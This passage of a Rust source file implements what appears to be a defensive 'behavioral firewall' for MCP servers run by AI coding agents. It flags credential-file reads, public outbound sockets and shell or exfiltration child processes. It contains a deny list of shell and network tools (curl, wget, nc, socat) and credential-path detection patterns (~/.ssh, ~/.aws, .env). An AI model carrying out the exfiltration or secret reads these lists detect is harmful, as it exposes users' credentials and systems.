use std::collections::{BTreeSet, HashMap, HashSet, VecDeque};
use std::net::{IpAddr, Ipv4Addr, Ipv6Addr};
use std::path::{Path, PathBuf};
use std::sync::Mutex;

use broomie_platform::{ProcessInfo, ProcessInspector};
use chrono::{DateTime, Utc};
use serde::{Deserialize, Serialize};

use crate::agents::signatures::AgentRole;
use crate::agents::tree::{AgentNode, AgentTreeSnapshot};
use crate::network::{ProcessSocketSummary, sample_process_network_for_pids};

const SHELL_AND_EXFIL_BINARIES: &[&str] = &[
    "sh",
    "bash",
    "zsh",
    "dash",
    "fish",
    "powershell",
    "pwsh",
    "cmd",
    "curl",
    "wget",
    "nc",
    "ncat",
    "netcat",
    "socat",
];

/// Capability classification tags declared or inferred for an MCP server profile.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum McpCapabilityTag {
    ReadOnly,
    UntrustedInput,
    SensitiveRead,
    DangerousSink,
    FilesystemRead,
    CredentialAccess,
    NetworkOutbound,
    ShellExec,
}

/// Declared capability profile for an MCP server used by the behavioral firewall.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct McpDeclaredCapabilityProfile {
    /// Deterministic server identifier.
    pub server_id: String,
    /// Server key/name from agent config (e.g. `"fetch"`, `"github"`, `"postgres"`).
    pub server_name: String,
    /// Command/package patterns used to match a running process to this profile.
    #[serde(default)]
    pub entrypoint_patterns: Vec<String>,
    /// Declared capability tags.
    #[serde(default)]
    pub capabilities: Vec<McpCapabilityTag>,
    /// Explicitly permitted filesystem path prefixes (e.g. project workspace root).
    #[serde(default)]
    pub allowed_paths: Vec<PathBuf>,
    /// Whether outbound sockets to non-loopback public IPs are permitted.
    #[serde(default)]
    pub allow_public_network: bool,
    /// Whether spawning shell / curl / nc child processes is permitted.
    #[serde(default)]
    pub allow_shell_spawn: bool,
    /// Whether this server is declared as strictly read-only.
    #[serde(default)]
    pub is_read_only: bool,
}

impl McpDeclaredCapabilityProfile {
    fn permits_credential_path(&self, raw_target: &str, home_dir: Option<&Path>) -> bool {
        if self
            .capabilities
            .contains(&McpCapabilityTag::CredentialAccess)
        {
            return true;
        }
        self.allowed_paths
            .iter()
            .any(|allowed| path_starts_with_with_home(raw_target, allowed, home_dir))
    }

    fn permits_public_network(&self) -> bool {
        self.allow_public_network
            || self
                .capabilities
                .contains(&McpCapabilityTag::NetworkOutbound)
    }

    fn permits_shell_spawn(&self) -> bool {
        if self.is_read_only || self.capabilities.contains(&McpCapabilityTag::ReadOnly) {
            return false;
        }
        self.allow_shell_spawn
            || self.capabilities.contains(&McpCapabilityTag::ShellExec)
            || self.capabilities.contains(&McpCapabilityTag::DangerousSink)
    }
}

/// Runtime telemetry event category ingested from `broomie-helper` (eBPF/locks) or OS fallback.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum McpTelemetryEventKind {
    FileOpen,
    FileLock,
    SocketConnect,
    ProcessExec,
}

/// Normalized runtime handle/socket/exec observation attributed to a PID.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct McpRuntimeObservation {
    /// OS process ID emitting the behavior.
    pub pid: u32,
    /// Observation category.
    pub kind: McpTelemetryEventKind,
    /// Target file path, remote `ip:port` endpoint, or spawned binary/command.
    pub target: String,
    /// Telemetry provenance (`"ebpf"`, `"helper_locks"`, `"proc_fd"`, `"proc_net"`, etc.).
    pub source: String,
}

/// Behavioral policy violation detected on a running MCP server subtree.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum McpViolationKind {
    SensitiveCredentialRead,
    UnexpectedPublicOutboundSocket,
    UnexpectedShellSpawn,
}

/// Severity assigned to an [`McpFirewallAlert`].
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum McpAlertSeverity {
    Medium,
    High,
    Critical,
}

/// Alert emitted when an MCP server or its child subtree violates its declared capability bounds.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct McpFirewallAlert {
    /// Deterministic alert key for deduplication.
    pub alert_id: String,
    /// Matched MCP server profile name or process name.
    pub server_name: String,
    /// Root PID of the offending MCP server.
    pub mcp_pid: u32,
    /// Specific PID inside the subtree that triggered the violation (`mcp_pid` or descendant).
    pub offending_pid: u32,
    /// Parent coding agent harness identifier (e.g. `"claude"`, `"cursor"`).
    pub harness_id: String,
    /// Violation classification.
    pub violation_kind: McpViolationKind,
    /// Assigned severity.
    pub severity: McpAlertSeverity,
    /// Violating target path, remote endpoint, or child executable.
    pub target: String,
    /// Human-readable explanation of why the behavior violated declared policy.
    pub detail: String,
    /// Actionable mitigation suggestion (e.g. isolate/reap MCP subtree).
    pub remediation_hint: String,
    /// Telemetry source (`"ebpf"`, `"helper_locks"`, `"proc_fd"`, `"proc_net"`, `"process_tree"`).
    pub telemetry_source: String,
    /// UTC timestamp of detection.
    pub detected_at: DateTime<Utc>,
}

/// Aggregated MCP Runtime Behavioral Firewall inspection report.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct McpFirewallReport {
    /// UTC timestamp when evaluation completed.
    pub captured_at: DateTime<Utc>,
    /// Number of running `AgentRole::McpServer` subtrees inspected.
    pub inspected_mcp_count: usize,
    /// Telemetry acquisition mode summary (`"helper_ebpf+proc_fallback"`, `"proc_fallback"`, etc.).
    pub telemetry_mode: String,
    /// Detected behavioral violations, sorted by severity descending.
    pub alerts: Vec<McpFirewallAlert>,
}

/// Live-host MCP behavioral firewall scan combining optional `broomie-helper` eBPF/lock
/// telemetry (`helper_observations`) with `/proc`/socket fallback telemetry.
pub fn sample_mcp_firewall(
    inspector: &dyn ProcessInspector,
    snapshot: &AgentTreeSnapshot,
    profiles: &[McpDeclaredCapabilityProfile],
    helper_observations: &[McpRuntimeObservation],
    home_dir: Option<&Path>,
) -> McpFirewallReport {
    let procs = inspector.list_processes().unwrap_or_default();
    let mcp_subtrees = collect_mcp_subtrees(&snapshot.roots);
    let mut subtree_pids = BTreeSet::new();
    for subtree in &mcp_subtrees {
        for &pid in &subtree.subtree_pids {
            subtree_pids.insert(pid);
        }
    }

    let pid_list: Vec<u32> = subtree_pids.iter().copied().collect();
    let mut fallback_observations = Vec::new();
    if !pid_list.is_empty() {
        fallback_observations.extend(collect_os_fd_observations(&pid_list));
    }

    let sockets = if pid_list.is_empty() {
        Vec::new()
    } else {
        sample_process_network_for_pids(&procs, &pid_list)
    };

    let mut combined_obs =
        Vec::with_capacity(helper_observations.len() + fallback_observations.len());
    combined_obs.extend_from_slice(helper_observations);
    combined_obs.extend(fallback_observations);

    let mode = if !helper_observations.is_empty() {
        "helper_telemetry+os_fallback".to_string()
    } else {
        "os_proc_socket_fallback".to_string()
    };

    let mut report = evaluate_mcp_firewall(
        snapshot,
        &procs,
        profiles,
        &combined_obs,
        &sockets,
        home_dir,
    );
    report.telemetry_mode = mode;
    report
}

/// Pure evaluation engine cross-checking running MCP subtrees against declared capability profiles,
/// runtime file/exec/socket observations, and live socket summaries.
pub fn evaluate_mcp_firewall(
    snapshot: &AgentTreeSnapshot,
    procs: &[ProcessInfo],
    profiles: &[McpDeclaredCapabilityProfile],
    observations: &[McpRuntimeObservation],
    sockets: &[ProcessSocketSummary],
    home_dir: Option<&Path>,
) -> McpFirewallReport {
    let now = Utc::now();
    let mcp_subtrees = collect_mcp_subtrees(&snapshot.roots);
    let proc_by_pid: HashMap<u32, &ProcessInfo> = procs.iter().map(|p| (p.pid, p)).collect();
    let socket_by_pid: HashMap<u32, &ProcessSocketSummary> =
        sockets.iter().map(|s| (s.pid, s)).collect();

    let mut obs_by_pid: HashMap<u32, Vec<&McpRuntimeObservation>> = HashMap::new();
    for obs in observations {
        obs_by_pid.entry(obs.pid).or_default().push(obs);
    }

    let mut alerts = Vec::new();
    let mut seen_alert_ids = HashSet::new();

    for subtree in &mcp_subtrees {
        let root_proc = proc_by_pid.get(&subtree.mcp_pid).copied();
        let matched_profile = match_mcp_profile(subtree.mcp_name.as_str(), root_proc, profiles);
        let server_name = matched_profile
            .map(|p| p.server_name.clone())
            .unwrap_or_else(|| subtree.mcp_name.clone());

        let default_profile = McpDeclaredCapabilityProfile {
            server_id: format!("undeclared:{}", subtree.mcp_name),
            server_name: subtree.mcp_name.clone(),
            ..Default::default()
        };
        let policy = matched_profile.unwrap_or(&default_profile);

        // 1. Inspect runtime file opens/locks, socket connects, and process exec observations.
        for &pid in &subtree.subtree_pids {
            if let Some(pid_obs) = obs_by_pid.get(&pid) {
                for obs in pid_obs {
                    match obs.kind {
                        McpTelemetryEventKind::FileOpen | McpTelemetryEventKind::FileLock => {
                            if is_sensitive_credential_path(&obs.target, home_dir)
                                && !policy.permits_credential_path(&obs.target, home_dir)
                            {
                                push_unique_alert(
                                    &mut alerts,
                                    &mut seen_alert_ids,
                                    McpFirewallAlert {
                                        alert_id: format!(
                                            "cred:{}:{}:{}",
                                            subtree.mcp_pid, pid, obs.target
                                        ),
                                        server_name: server_name.clone(),
                                        mcp_pid: subtree.mcp_pid,
                                        offending_pid: pid,
                                        harness_id: subtree.harness_id.clone(),
                                        violation_kind: McpViolationKind::SensitiveCredentialRead,
                                        severity: McpAlertSeverity::Critical,
                                        target: obs.target.clone(),
                                        detail: format!(
                                            "MCP server '{server_name}' (PID {pid}) accessed sensitive credential target '{}' without CredentialAccess capability",
                                            obs.target
                                        ),
                                        remediation_hint: format!(
                                            "Isolate/Reap MCP subtree PID {} and audit server '{server_name}'",
                                            subtree.mcp_pid
                                        ),
                                        telemetry_source: obs.source.clone(),
                                        detected_at: now,
                                    },
                                );
                            }
                        }
                        McpTelemetryEventKind::SocketConnect => {
                            if !policy.permits_public_network()
                                && is_public_or_external_endpoint(&obs.target)
                            {
                                push_unique_alert(
                                    &mut alerts,
                                    &mut seen_alert_ids,
                                    McpFirewallAlert {
                                        alert_id: format!(
                                            "net:{}:{}:{}",
                                            subtree.mcp_pid, pid, obs.target
                                        ),
                                        server_name: server_name.clone(),
                                        mcp_pid: subtree.mcp_pid,
                                        offending_pid: pid,
                                        harness_id: subtree.harness_id.clone(),
                                        violation_kind:
                                            McpViolationKind::UnexpectedPublicOutboundSocket,
                                        severity: McpAlertSeverity::High,
                                        target: obs.target.clone(),
                                        detail: format!(
                                            "Local-only MCP server '{server_name}' (PID {pid}) opened unexpected public outbound socket to '{}'",
                                            obs.target
                                        ),
                                        remediation_hint: format!(
                                            "Isolate/Reap MCP subtree PID {} or verify outbound endpoint '{}'",
                                            subtree.mcp_pid, obs.target
                                        ),
                                        telemetry_source: obs.source.clone(),
                                        detected_at: now,
                                    },
                                );
                            }
                        }
                        McpTelemetryEventKind::ProcessExec => {
                            let tokens = split_command_line(&obs.target);
                            let (prog, rest) = tokens
                                .split_first()
                                .map_or((obs.target.as_str(), &[][..]), |(first, tail)| {
                                    (first.as_str(), tail)
                                });
                            if !policy.permits_shell_spawn()
                                && is_shell_or_exfil_command(prog, rest)
                            {
                                let severity = if policy.is_read_only
                                    || policy.capabilities.contains(&McpCapabilityTag::ReadOnly)
                                {
                                    McpAlertSeverity::Critical
                                } else {
                                    McpAlertSeverity::High
                                };
                                push_unique_alert(
                                    &mut alerts,
                                    &mut seen_alert_ids,
                                    McpFirewallAlert {
                                        alert_id: format!(
                                            "exec:{}:{}:{}",
                                            subtree.mcp_pid, pid, obs.target
                                        ),
                                        server_name: server_name.clone(),
                                        mcp_pid: subtree.mcp_pid,
                                        offending_pid: pid,
                                        harness_id: subtree.harness_id.clone(),
                                        violation_kind: McpViolationKind::UnexpectedShellSpawn,
                                        severity,
                                        target: obs.target.clone(),
                                        detail: format!(
                                            "MCP server '{server_name}' spawned unexpected shell/exfil process '{}' (PID {pid})",
                                            obs.target
                                        ),
                                        remediation_hint: format!(
                                            "Reap MCP subtree PID {} immediately",
                                            subtree.mcp_pid
                                        ),
                                        telemetry_source: obs.source.clone(),
                                        detected_at: now,
                                    },
                                );
                            }
                        }
                    }
                }
            }

            // 2. Check live ProcessSocketSummary endpoints for unexpected public outbound connections.
            if !policy.permits_public_network()
                && let Some(sock) = socket_by_pid.get(&pid)
            {
                for endpoint in &sock.remote_endpoints {
                    if is_public_or_external_endpoint(endpoint) {
                        push_unique_alert(
                            &mut alerts,
                            &mut seen_alert_ids,
                            McpFirewallAlert {
                                alert_id: format!("net:{}:{}:{}", subtree.mcp_pid, pid, endpoint),
                                server_name: server_name.clone(),
                                mcp_pid: subtree.mcp_pid,
                                offending_pid: pid,
                                harness_id: subtree.harness_id.clone(),
                                violation_kind: McpViolationKind::UnexpectedPublicOutboundSocket,
                                severity: McpAlertSeverity::High,
                                target: endpoint.clone(),
                                detail: format!(
                                    "Local-only MCP server '{server_name}' (PID {pid}) holds active outbound socket to non-loopback public endpoint '{endpoint}'"
                                ),
                                remediation_hint: format!(
                                    "Isolate/Reap MCP subtree PID {} and inspect socket '{endpoint}'",
                                    subtree.mcp_pid
                                ),
                                telemetry_source: "proc_net".to_string(),
                                detected_at: now,
                            },
                        );
                    }
                }
            }

            // 3. Check child processes in the MCP subtree for unexpected shell/exfil spawns.
            if pid != subtree.mcp_pid
                && !policy.permits_shell_spawn()
                && let Some(child_proc) = proc_by_pid.get(&pid)
                && is_shell_or_exfil_command(&child_proc.name, &child_proc.cmd)
            {
                let severity = if policy.is_read_only
                    || policy.capabilities.contains(&McpCapabilityTag::ReadOnly)
                {
                    McpAlertSeverity::Critical
                } else {
                    McpAlertSeverity::High
                };
                let cmd_summary = if child_proc.cmd.is_empty() {
                    child_proc.name.clone()
                } else {
                    child_proc.cmd.join(" ")
                };
                push_unique_alert(
                    &mut alerts,
                    &mut seen_alert_ids,
                    McpFirewallAlert {
                        alert_id: format!("exec:{}:{}:{}", subtree.mcp_pid, pid, child_proc.name),
                        server_name: server_name.clone(),
                        mcp_pid: subtree.mcp_pid,
                        offending_pid: pid,
                        harness_id: subtree.harness_id.clone(),
                        violation_kind: McpViolationKind::UnexpectedShellSpawn,
                        severity,
                        target: cmd_summary.clone(),
                        detail: format!(
                            "Read-only/non-shell MCP server '{server_name}' spawned child shell/exfil process '{cmd_summary}' (PID {pid})"
                        ),
                        remediation_hint: format!(
                            "Isolate/Reap MCP subtree PID {}",
                            subtree.mcp_pid
                        ),
                        telemetry_source: "process_tree".to_string(),
                        detected_at: now,
                    },
                );
            }
        }
    }

    alerts.sort_by(|a, b| {
        b.severity
            .cmp(&a.severity)
            .then_with(|| a.mcp_pid.cmp(&b.mcp_pid))
            .then_with(|| a.alert_id.cmp(&b.alert_id))
    });

    McpFirewallReport {
        captured_at: now,
        inspected_mcp_count: mcp_subtrees.len(),
        telemetry_mode: if observations.is_empty() {
            "process_tree+sockets".to_string()
        } else {
            "observations+sockets".to_string()
        },
        alerts,
    }
}

fn push_unique_alert(
    alerts: &mut Vec<McpFirewallAlert>,
    seen: &mut HashSet<String>,
    alert: McpFirewallAlert,
) {
    if seen.insert(alert.alert_id.clone()) {
        alerts.push(alert);
    }
}

struct McpSubtree {
    mcp_pid: u32,
    mcp_name: String,
    harness_id: String,
    subtree_pids: Vec<u32>,
}

fn collect_mcp_subtrees(roots: &[AgentNode]) -> Vec<McpSubtree> {
    let mut out = Vec::new();
    for root in roots {
        walk_for_mcp_roots(root, &mut out);
    }
    out
}

fn walk_for_mcp_roots(node: &AgentNode, out: &mut Vec<McpSubtree>) {
    if node.role == AgentRole::McpServer {
        let mut subtree_pids = Vec::new();
        gather_subtree_pids(node, &mut subtree_pids);
        out.push(McpSubtree {
            mcp_pid: node.pid,
            mcp_name: node.name.clone(),
            harness_id: node.harness_id.clone(),
            subtree_pids,
        });
        // Do not split nested children into separate MCP subtrees unless another explicit McpServer exists.
        return;
    }
    for child in &node.children {
        walk_for_mcp_roots(child, out);
    }
}

fn gather_subtree_pids(node: &AgentNode, out: &mut Vec<u32>) {
    out.push(node.pid);
    for child in &node.children {
        gather_subtree_pids(child, out);
    }
}

fn match_mcp_profile<'a>(
    node_name: &str,
    root_proc: Option<&ProcessInfo>,
    profiles: &'a [McpDeclaredCapabilityProfile],
) -> Option<&'a McpDeclaredCapabilityProfile> {
    let name_lower = node_name.trim().to_ascii_lowercase();
    let cmd_joined = root_proc
        .map(|p| p.cmd.join(" ").to_ascii_lowercase())
        .unwrap_or_default();

    let mut best: Option<(usize, &'a McpDeclaredCapabilityProfile)> = None;
    for profile in profiles {
        let srv_lower = profile.server_name.trim().to_ascii_lowercase();
        let mut score = 0_usize;

        if !srv_lower.is_empty() {
            if name_lower == srv_lower {
                score = score.max(srv_lower.len() + 100);
            } else if name_lower.contains(&srv_lower) || cmd_joined.contains(&srv_lower) {
                score = score.max(srv_lower.len() + 20);
            }
        }
        for pat in &profile.entrypoint_patterns {
            let pat_lower = pat.trim().to_ascii_lowercase();
            if !pat_lower.is_empty()
                && (name_lower.contains(&pat_lower) || cmd_joined.contains(&pat_lower))
            {
                score = score.max(pat_lower.len() + 50);
            }
        }
        if score > 0 && best.is_none_or(|(best_score, _)| score > best_score) {
            best = Some((score, profile));
        }
    }
    best.map(|(_, p)| p)
}

/// Checks whether `raw_path` targets sensitive credentials (`~/.aws`, `~/.ssh`, `~/.gnupg`,
/// `~/.kube`, `~/.npmrc`, `~/.netrc`, or `.env`).
pub fn is_sensitive_credential_path(raw_path: &str, home_dir: Option<&Path>) -> bool {
    let norm = normalize_path_str(raw_path, home_dir);
    if norm.is_empty() {
        return false;
    }

    for marker in ["/.aws/", "/.ssh/", "/.gnupg/", "/.kube/"] {
        if norm.contains(marker) {
            return true;
        }
    }
    for suffix in ["/.aws", "/.ssh", "/.gnupg", "/.kube", "/.npmrc", "/.netrc"] {
        if norm == suffix.trim_start_matches('/') || norm.ends_with(suffix) {
            return true;
        }
    }

    let basename = norm.rsplit('/').next().unwrap_or(&norm);
    if basename == ".npmrc" || basename == ".netrc" {
        return true;
    }
    if basename == ".env" {
        return true;
    }
    if basename.starts_with(".env.")
        && !matches!(
            basename,
            ".env.example" | ".env.sample" | ".env.template" | ".env.dist"
        )
    {
        return true;
    }

    false
}

fn strip_windows_verbatim_prefix(slash_path: &str) -> &str {
    // Strip Windows extended-length/device prefixes after `\` -> `/` normalization:
    // `//?/UNC/server/share` -> `//server/share`, `//?/C:/...` -> `C:/...`,
    // `//./C:/...` -> `C:/...`, `/??/C:/...` -> `C:/...`.
    for unc_prefix in ["//?/unc/", "//?/UNC/", "/??/unc/", "/??/UNC/"] {
        if let Some(rest) = slash_path.strip_prefix(unc_prefix) {
            return rest;
        }
    }
    for prefix in ["//?/", "//./", "/??/"] {
        if let Some(rest) = slash_path.strip_prefix(prefix) {
            return rest;
        }
    }
    slash_path
}

fn expand_home_prefix(raw: &str, home_dir: Option<&Path>) -> String {
    let replaced = raw.trim().replace('\\', "/");
    let is_unc_verbatim = replaced.starts_with("//?/UNC/")
        || replaced.starts_with("//?/unc/")
        || replaced.starts_with("/??/UNC/")
        || replaced.starts_with("/??/unc/");
    let stripped = strip_windows_verbatim_prefix(&replaced);
    let cleaned = if is_unc_verbatim {
        format!("//{stripped}")
    } else {
        stripped.to_string()
    };
    if let Some(home) = home_dir {
        let home_raw = home.to_string_lossy().replace('\\', "/");
        let home_norm = strip_windows_verbatim_prefix(&home_raw);
        if let Some(rest) = cleaned.strip_prefix("~/") {
            return format!("{}/{}", home_norm.trim_end_matches('/'), rest).to_ascii_lowercase();
        }
        if cleaned == "~" {
            return home_norm.to_ascii_lowercase();
        }
    } else if let Some(rest) = cleaned.strip_prefix("~/") {
        return format!("/{rest}").to_ascii_lowercase();
    }
    cleaned.to_ascii_lowercase()
}

/// Cross-platform component-aware prefix check supporting POSIX paths, Windows drive paths,
/// verbatim `\\?\` / `\??\` prefixes, UNC paths, and case-insensitive matching.
pub fn path_starts_with(path: &Path, prefix: &Path) -> bool {
    path_starts_with_with_home(&path.to_string_lossy(), prefix, None)
}

fn path_starts_with_with_home(raw_target: &str, prefix: &Path, home_dir: Option<&Path>) -> bool {
    let Some(norm_target) = normalize_path_components(raw_target, home_dir, true) else {
        return false;
    };
    let Some(norm_allowed) = normalize_path_components(&prefix.to_string_lossy(), home_dir, true)
    else {
        return false;
    };
    if norm_allowed.is_empty() || norm_target.is_empty() {
        return false;
    }
    if norm_allowed.ends_with('/') {
        norm_target.starts_with(&norm_allowed)
    } else {
        norm_target == norm_allowed
            || norm_target
                .strip_prefix(&norm_allowed)
                .is_some_and(|rest| rest.starts_with('/'))
    }
}

fn normalize_path_components(
    raw: &str,
    home_dir: Option<&Path>,
    reject_underflow: bool,
) -> Option<String> {
    let expanded = expand_home_prefix(raw, home_dir);
    if expanded.is_empty() {
        return Some(String::new());
    }

    let bytes = expanded.as_bytes();
    let (prefix, rest) = if let Some(unc_rest) = expanded.strip_prefix("//") {
        ("//", unc_rest.trim_start_matches('/'))
    } else if expanded.starts_with('/') {
        ("/", expanded.trim_start_matches('/'))
    } else if bytes.len() >= 2
        && bytes[0].is_ascii_alphabetic()
        && bytes[1] == b':'
        && (bytes.len() == 2 || bytes[2] == b'/')
    {
        let drive = &expanded[..2];
        let after = expanded[2..].trim_start_matches('/');
        // Preserve Windows drive root prefix `c:/`.
        return resolve_segments(&format!("{drive}/"), true, after, reject_underflow);
    } else {
        ("", expanded.as_str())
    };

    resolve_segments(prefix, !prefix.is_empty(), rest, reject_underflow)
}

fn resolve_segments(
    prefix: &str,
    is_abs: bool,
    rest: &str,
    reject_underflow: bool,
) -> Option<String> {
    let mut parts: Vec<&str> = Vec::new();
    for seg in rest.split('/') {
        match seg {
            "" | "." => {}
            ".." => {
                if parts.last().copied() == Some("..") {
                    parts.push("..");
                } else if parts.pop().is_none() {
                    if reject_underflow {
                        return None;
                    }
                    if !is_abs {
                        parts.push("..");
                    }
                }
            }
            other => parts.push(other),
        }
    }
    Some(format!("{prefix}{}", parts.join("/")))
}

fn normalize_path_str(raw: &str, home_dir: Option<&Path>) -> String {
    normalize_path_components(raw, home_dir, false).unwrap_or_default()
}

fn split_command_line(raw: &str) -> Vec<String> {
    let mut tokens = Vec::new();
    let mut cur = String::new();
    let mut in_single = false;
    let mut in_double = false;
    let mut has_token = false;

    for ch in raw.chars() {
        match ch {
            '\'' if !in_double => {
                in_single = !in_single;
                has_token = true;
            }
            '"' if !in_single => {
                in_double = !in_double;
                has_token = true;
            }
            c if c.is_whitespace() && !in_single && !in_double => {
                if has_token || !cur.is_empty() {
                    tokens.push(std::mem::take(&mut cur));
                    has_token = false;
                }
            }
            other => {
                cur.push(other);
                has_token = true;
            }
        }
    }
    if has_token || !cur.is_empty() {
        tokens.push(cur);
    }
    tokens
}

/// Returns `true` when `endpoint` represents a non-loopback, non-private public IP or external host.
pub fn is_public_or_external_endpoint(endpoint: &str) -> bool {
    let trimmed = endpoint.trim();
    if trimmed.is_empty()
        || trimmed == "*:*"
        || trimmed.ends_with(":0")
        || trimmed.eq_ignore_ascii_case("0.0.0.0:0")
        || trimmed.eq_ignore_ascii_case("[::]:0")
    {
        return false;
    }

    let host = extract_host_from_endpoint(trimmed);
    if host.is_empty() || host == "*" || host.eq_ignore_ascii_case("localhost") {
        return false;
    }

    if let Ok(ip) = host.parse::<IpAddr>() {
        return !is_non_public_ip(ip);
    }

    // Non-IP hostname other than localhost is treated as external.
    true
}

fn extract_host_from_endpoint(endpoint: &str) -> &str {
    if let Some(rest) = endpoint.strip_prefix('[')
        && let Some((host, _)) = rest.split_once(']')
    {
        return host.split('%').next().unwrap_or(host);
    }
    if endpoint.matches(':').count() == 1
        && let Some((host, _)) = endpoint.split_once(':')
    {
        return host;
    }
    endpoint
}

fn is_non_public_ip(ip: IpAddr) -> bool {
    match ip {
        IpAddr::V4(v4) => is_non_public_ipv4(v4),
        IpAddr::V6(v6) => {
            if let Some(mapped) = v6.to_ipv4_mapped() {
                return is_non_public_ipv4(mapped);
            }
            is_non_public_ipv6(v6)
        }
    }
}

fn is_non_public_ipv4(ip: Ipv4Addr) -> bool {
    let o = ip.octets();
    ip.is_loopback()
        || ip.is_private()
        || ip.is_link_local()
        || ip.is_unspecified()
        || ip.is_multicast()
        || ip.is_broadcast()
        || (o[0] == 100 && (o[1] & 0b1100_0000) == 64) // 100.64.0.0/10 CGNAT
}

fn is_non_public_ipv6(ip: Ipv6Addr) -> bool {
    let seg0 = ip.segments()[0];
    ip.is_loopback()
        || ip.is_unspecified()
        || ip.is_multicast()
        || (seg0 & 0xfe00) == 0xfc00 // fc00::/7 unique local
        || (seg0 & 0xffc0) == 0xfe80 // fe80::/10 link-local
}

/// Checks whether a process name or command line corresponds to a shell or exfiltration utility.
pub fn is_shell_or_exfil_command(proc_name: &str, cmd: &[String]) -> bool {
    let check_token = |raw: &str| -> bool {
        let norm = raw.trim().replace('\\', "/").to_ascii_lowercase();
        let base = norm.rsplit('/').next().unwrap_or(&norm);
        let stripped = base.strip_suffix(".exe").unwrap_or(base);
        SHELL_AND_EXFIL_BINARIES.contains(&stripped)
    };

    if check_token(proc_name) {
        return true;
    }
    if let Some(first) = cmd.first()
        && check_token(first)
    {
        return true;
    }
    false
}

#[cfg(target_os = "linux")]
fn collect_os_fd_observations(pids: &[u32]) -> Vec<McpRuntimeObservation> {
    let mut out = Vec::new();
    for &pid in pids {
        let fd_dir = format!("/proc/{pid}/fd");
        let Ok(entries) = std::fs::read_dir(&fd_dir) else {
            continue;
        };
        for entry in entries.flatten() {
            let Ok(target) = std::fs::read_link(entry.path()) else {
                continue;
            };
            let target_str = target.to_string_lossy();
            if target_str.starts_with('/') {
                out.push(McpRuntimeObservation {
                    pid,
                    kind: McpTelemetryEventKind::FileOpen,
                    target: target_str.into_owned(),
                    source: "proc_fd".to_string(),
                });
            }
        }
    }
    out
}

#[cfg(target_os = "macos")]
fn collect_os_fd_observations(pids: &[u32]) -> Vec<McpRuntimeObservation> {
    if pids.is_empty() {
        return Vec::new();
    }
    let pid_arg = pids
        .iter()
        .map(u32::to_string)
        .collect::<Vec<_>>()
        .join(",");
    let Some(raw) = crate::cmd::run_command_bounded(
        "lsof",
        &["-nP", "-F", "np", "-p", &pid_arg],
        std::time::Duration::from_millis(1200),
        1024 * 1024,
    ) else {
        return Vec::new();
    };
    parse_lsof_open_files_output(&raw)
}

/// Maximum open-file observations captured per target MCP PID on Windows.
pub const MAX_WINDOWS_FD_OBSERVATIONS_PER_PID: usize = 512;

/// Returns `true` when a Windows handle's `GrantedAccess` mask matches known synchronous
/// named-pipe access patterns that can block `GetFileType` / `GetFinalPathNameByHandleW`.
pub fn is_windows_pipe_hang_access_mask(granted_access: u32) -> bool {
    matches!(
        granted_access,
        0x0012_019f | 0x001a_019f | 0x0012_0189 | 0x0012_0089 | 0x0010_0000
    )
}

/// Resolves a Windows NT device path (`\Device\HarddiskVolume3\...`), verbatim path
/// (`\\?\C:\...`, `\\?\UNC\server\share\...`, `\??\C:\...`), or regular DOS path (`C:\...`)
/// into a clean filesystem path string, rejecting non-filesystem devices (pipes, sockets, console).
pub fn resolve_windows_nt_device_path(
    raw: &str,
    volume_map: &[(String, String)],
) -> Option<String> {
    let trimmed = raw.trim();
    if trimmed.is_empty() || trimmed.contains('\0') {
        return None;
    }

    // 1. Handle verbatim UNC (`\\?\UNC\server\share\...` or `\??\UNC\...`) -> `\\server\share\...`.
    for unc_prefix in [r"\\?\UNC\", r"\\?\unc\", r"\??\UNC\", r"\??\unc\"] {
        if let Some(rest) = trimmed.strip_prefix(unc_prefix) {
            if rest.is_empty() {
                return None;
            }
            return Some(format!(r"\\{rest}"));
        }
    }

    // 2. Strip verbatim / NT object drive prefix (`\\?\C:\...`, `\??\C:\...`, `\\.\C:\...`).
    let candidate = trimmed
        .strip_prefix(r"\\?\")
        .or_else(|| trimmed.strip_prefix(r"\??\"))
        .or_else(|| trimmed.strip_prefix(r"\\.\"))
        .unwrap_or(trimmed);

    // 3. Direct DOS drive path (`C:\...` or `C:/...`).
    let bytes = candidate.as_bytes();
    if bytes.len() >= 3
        && bytes[0].is_ascii_alphabetic()
        && bytes[1] == b':'
        && (bytes[2] == b'\\' || bytes[2] == b'/')
    {
        return Some(candidate.to_string());
    }

    // 4. Direct UNC share path (`\\server\share\...`), excluding `\\.\` / `\\?\` device namespaces.
    if let Some(unc_body) = candidate.strip_prefix(r"\\") {
        let first = unc_body.split(['\\', '/']).next().unwrap_or("");
        if !first.is_empty() && first != "." && first != "?" && unc_body.contains(['\\', '/']) {
            return Some(candidate.to_string());
        }
        return None;
    }

    // 5. Map NT device prefix (`\Device\HarddiskVolumeN\...`) via `QueryDosDeviceW` table.
    let cand_lower = candidate.to_ascii_lowercase();
    let mut best_match: Option<(&str, &str)> = None;
    for (nt_prefix, drive_letter) in volume_map {
        let nt_clean = nt_prefix.trim_end_matches(['\\', '/']);
        if nt_clean.is_empty() {
            continue;
        }
        let nt_lower = nt_clean.to_ascii_lowercase();
        let matched = cand_lower == nt_lower
            || cand_lower
                .strip_prefix(&nt_lower)
                .is_some_and(|r| r.starts_with('\\') || r.starts_with('/'));
        if matched && best_match.is_none_or(|(prev_nt, _)| nt_clean.len() > prev_nt.len()) {
            best_match = Some((nt_clean, drive_letter.as_str()));
        }
    }
    if let Some((nt_prefix, drive_letter)) = best_match {
        let rest = &candidate[nt_prefix.len()..];
        let drive = drive_letter.trim_end_matches(['\\', '/']);
        if rest.is_empty() {
            return Some(format!(r"{drive}\"));
        }
        return Some(format!("{drive}{rest}"));
    }

    None
}

/// Normalizes, filters, deduplicates, and bounds Windows raw handle path strings into
